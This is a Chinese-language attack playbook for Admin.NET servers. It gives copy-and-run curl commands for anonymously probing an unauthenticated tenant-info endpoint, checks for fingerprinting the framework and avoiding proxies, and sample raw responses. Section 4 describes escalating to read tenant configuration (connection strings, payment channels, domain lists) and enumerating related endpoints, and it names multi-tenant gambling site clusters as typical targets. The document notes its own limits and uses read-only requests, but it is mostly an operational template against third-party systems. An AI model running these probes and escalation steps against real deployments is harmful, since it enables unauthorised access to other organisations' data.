# Admin.NET /{prefix}/api/sysTenant/sysInfo/{tenantId} 未鉴权匿名可达（业务层）

## 0. 前置条件与指纹

- 目标为 **Admin.NET** 系后端（.NET，Furion 统一响应信封）：
  `{"code":<int>,"type":"error","message":"...","result":null,"extras":null,"time":"..."}`
  且业务错误常以 **HTTP 200 + JSON code 字段** 返回（401 也是 200 信封，别只看 HTTP 状态码）。
- 框架指纹：请求任意不存在路由，404 响应带 **`X-Powered-By: Admin.NET`** 且 body 为 0 字节。
- API 前缀不一定是默认的 `/api`：本例为 **`/apinet`**。前缀必须从目标前端 runtimeConfig / 已确认的其它业务接口取得，**不要默认 /api**。
- 零凭据：不带 `Authorization`、不带 `Cookie`。
- 全程 **`curl --noproxy '*'`** 直连（python：`trust_env=False`）。走本机/平台代理是本类目标第一假阴性来源。

```bash
H=https://<api-host>        # 目标 API 域（多租户站群常为独立 api 域，不是静态站域）
P=/apinet                   # 真实前缀，示例值
B="$H$P/api"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
```

## 1. 四发判定（照抄可跑）

```bash
# ① 正控：匿名打 sysInfo，期望"进入业务层"而不是 401/403
curl -sk --noproxy '*' --http1.1 -A "$UA" \
     -H 'Accept: application/json, text/plain, */*' \
     -D - "$B/sysTenant/sysInfo/3"

# 命中样例（HTTP 200 / ~146B）：
# {"code":400,"type":"error","message":"租户信息不存在:3","result":null,"extras":null,"time":"2026-11-10T21:52:39Z"}

# ② 模型绑定层证明：非法类型参数。若回模型校验细节，说明 handler 真实执行、不是统一兜底信封
curl -sk --noproxy '*' --http1.1 -A "$UA" "$B/sysTenant/sysInfo/abc"

# 命中样例（HTTP 200 / ~190B）：
# {"code":400,"message":"{\"tenantId\":[\"The value 'abc' is not valid.\"]}"}

# ③ 同控制器族对照（应全部 401，证明鉴权中间件本身存在 → 差异是"单端点"级别）
for p in sysTenant/tenantDbList sysTenant/page sysTenant/userList; do
  printf '== %s  ' "$p"
  curl -sk --noproxy '*' --http1.1 -A "$UA" -o - "$B/$p"; echo
done
# 期望：{"code":401,"message":"401 登录已过期，请重新登录"}（HTTP 200）

# ④ 负控：不存在路由 → 404 / 0B + X-Powered-By: Admin.NET
#    用来证明前缀与路由判定正确，排除"全站都不走鉴权 / 前缀写错全 404"的误判
curl -sk --noproxy '*' --http1.1 -A "$UA" -D - "$B/zzznegXXXX" | head -20
```

## 2. 判据（四条全满足才认定"未鉴权可达业务层"）

1. ① 返回 **HTTP 200 + 业务 code（400/500…）**，且 message 是业务语义（如「租户信息不存在:N」），**不是 401 登录失效**；
2. ② 回显 **模型绑定/参数校验细节**（字段名 + `The value 'abc' is not valid.`），说明请求穿过了鉴权层落到 MVC 绑定与 handler；
3. ③ 同控制器族其它端点 **401**（证明鉴权不是全站关闭，而是单端点漏挂/放开）；
4. ④ 负控 404 + 0B + `X-Powered-By: Admin.NET`（证明路由与框架指纹判断正确）。

任意一条不满足 → 不要写"未鉴权"结论，先修前缀/换直连/换端点复核。

## 3. 边界（必须如实写进报告）

- **可达业务层 ≠ 数据泄露**。测试 tenantId（本例 3 / 250 / 1）全部不存在时只能得到「租户信息不存在:N」，
  不能主张读取了租户配置、库连接串或账号数据。
- 该端点很可能是 Admin.NET 登录页/多租户站点选择器面向匿名访客的租户查询（`[AllowAnonymous]` 设计），
  属"预期行为"；按**访问控制粒度不一致的未鉴权探测面**记录，交由规划者判定是否升级。
- 全程只读 GET：零写、零金额、零账务影响。

## 4. 升级路径

1. 从登录页 / 前端 runtimeConfig / 站点配置下发里取**真实 tenantId**（多租户博彩站群常见 `gametableId` / `tenantId` 默认值或下拉项）；
2. 用真实 id 重放 ①：`GET $B/sysTenant/sysInfo/<真实id>`；
3. 若回吐租户配置（连接串、支付渠道、站点开关、域名列表等）→ 升级为 info-leak / 跨租户读取；
   若仍 400 → 该部署确实没有可枚举租户，止步于"可达"结论；
4. 同族可顺带枚举：`sysTenant/list`、`sysTenant/detail/{id}`、`sysTenant/ownTenantList` 等（同样先做 401 对照）。

## 5. 常见失败原因（假阴性排查）

| 现象 | 原因 | 处理 |
|---|---|---|
| 全部 404 / 0B + `X-Powered-By: Admin.NET` | 前缀写错（用了默认 `/api`） | 从目标前端配置/已知业务接口取真实前缀（本例 `/apinet`） |
| 401 / 502 / 000，或 body 被改写 | 走了本机/平台 HTTP 代理 | `curl --noproxy '*'`；python `requests(trust_env=False)` / `urllib ProxyHandler({})` |
| 所有 sysTenant 端点都 401 | 该部署给 sysInfo 也挂了 `[Authorize]`，或 token 门禁在网关层 | 本条不成立，换实例/换端点再试 |
| 无 `X-Powered-By: Admin.NET`、信封结构不同 | 目标不是 Admin.NET / 被反代剥头 | 先做框架指纹，再决定是否套本模板 |
| HTTP 200 但 code=401 message「登录已过期」 | 业务层自己返回的登录态判定 | 这是"鉴权生效"，不是命中 |

## 6. 原始报文（脱敏）

```http
GET /apinet/api/sysTenant/sysInfo/3 HTTP/1.1
Host: <api-host>
User-Agent: Mozilla/5.0 ...
Accept: application/json, text/plain, */*

HTTP/1.1 200 OK
{"code":400,"type":"error","message":"租户信息不存在:3","result":null,"extras":null,"time":"2026-11-10T21:52:39Z"}
```

```http
GET /apinet/api/sysTenant/sysInfo/abc HTTP/1.1
Host: <api-host>

HTTP/1.1 200 OK
{"code":400,"message":"{\"tenantId\":[\"The value 'abc' is not valid.\"]}"}
```

```http
GET /apinet/api/sysTenant/tenantDbList HTTP/1.1
Host: <api-host>

HTTP/1.1 200 OK
{"code":401,"message":"401 登录已过期，请重新登录"}
```

```http
GET /apinet/api/zzznegXXXX HTTP/1.1
Host: <api-host>

HTTP/1.1 404 Not Found
X-Powered-By: Admin.NET
(0 字节 body)
```